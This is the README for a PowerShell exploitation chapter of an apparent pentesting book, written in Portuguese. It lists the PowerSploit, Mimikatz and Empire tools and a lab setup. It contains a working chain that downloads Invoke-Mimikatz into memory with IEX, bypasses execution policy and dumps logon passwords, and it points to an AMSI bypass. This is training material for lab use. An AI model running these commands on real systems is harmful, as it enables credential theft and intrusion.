# Capítulo 16 — Exploração com PowerShell

## Arquivos

Os scripts deste capítulo dependem do ambiente do Capítulo 7
(`cloudsetup/setup.sh`) e do PowerSploit/Empire clonados localmente.

| Recurso | Origem |
| --- | --- |
| `PowerSploit` | clone em `../ch07/cloudsetup/dist/powersploit` |
| `Invoke-Mimikatz.ps1` | `Privesc/Invoke-Mimikatz.ps1` do PowerSploit |
| `Invoke-Seatbelt.ps1` | projeto Seatbelt (GhostPack) |
| `Invoke-winPEAS.ps1` | projeto winPEAS |
| `PowerView.ps1` | `Recon/PowerView.ps1` do PowerSploit |
| Empire | `../ch07/cloudsetup/dist/Empire` |

## Ambiente

- Windows Server 2019/2022 com usuário `target`;
- PowerShell 5.1 (o logging script block e `-EncodedCommand` descritos no
  capítulo são do PowerShell 5);
- servidor HTTP local (Python) para servir os scripts.

## Uso

```powershell
Set-ExecutionPolicy -Scope Process -ExecutionPolicy Bypass
IEX (New-Object Net.WebClient).DownloadString('http://10.0.0.40/ps/Privesc/Invoke-Mimikatz.ps1')
Invoke-Mimikatz -Command "privilege::debug" "sekurlsa::logonpasswords"
```

No Kali, o servidor que serve o PowerSploit (já renomeado para `ps`):

```bash
cd ~ && python3 -m http.server 80
```

## Observações de auditoria

- `-EncodedCommand` exige UTF-16LE antes do Base64; exemplos do capítulo
  usam `[Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes(...))`.
- O AMSI bloqueia scripts baixados da internet; o bypass com `amsi.ps1` é
  apenas demonstrativo e deve rodar em VM sem Defender.
- O Empire atual expõe `ps-empire server|client` (v4+); o comando
  `powershell-empire` citado no capítulo continua disponível em pacotes
  antigos.

## Problemas comuns

| Sintoma | Causa | Solução |
| --- | --- | --- |
| "This script contains malicious content" | AMSI | use o bypass do lab em VM sem antivírus | 
| Empire port in use | nginx/apache | `sudo systemctl stop nginx` |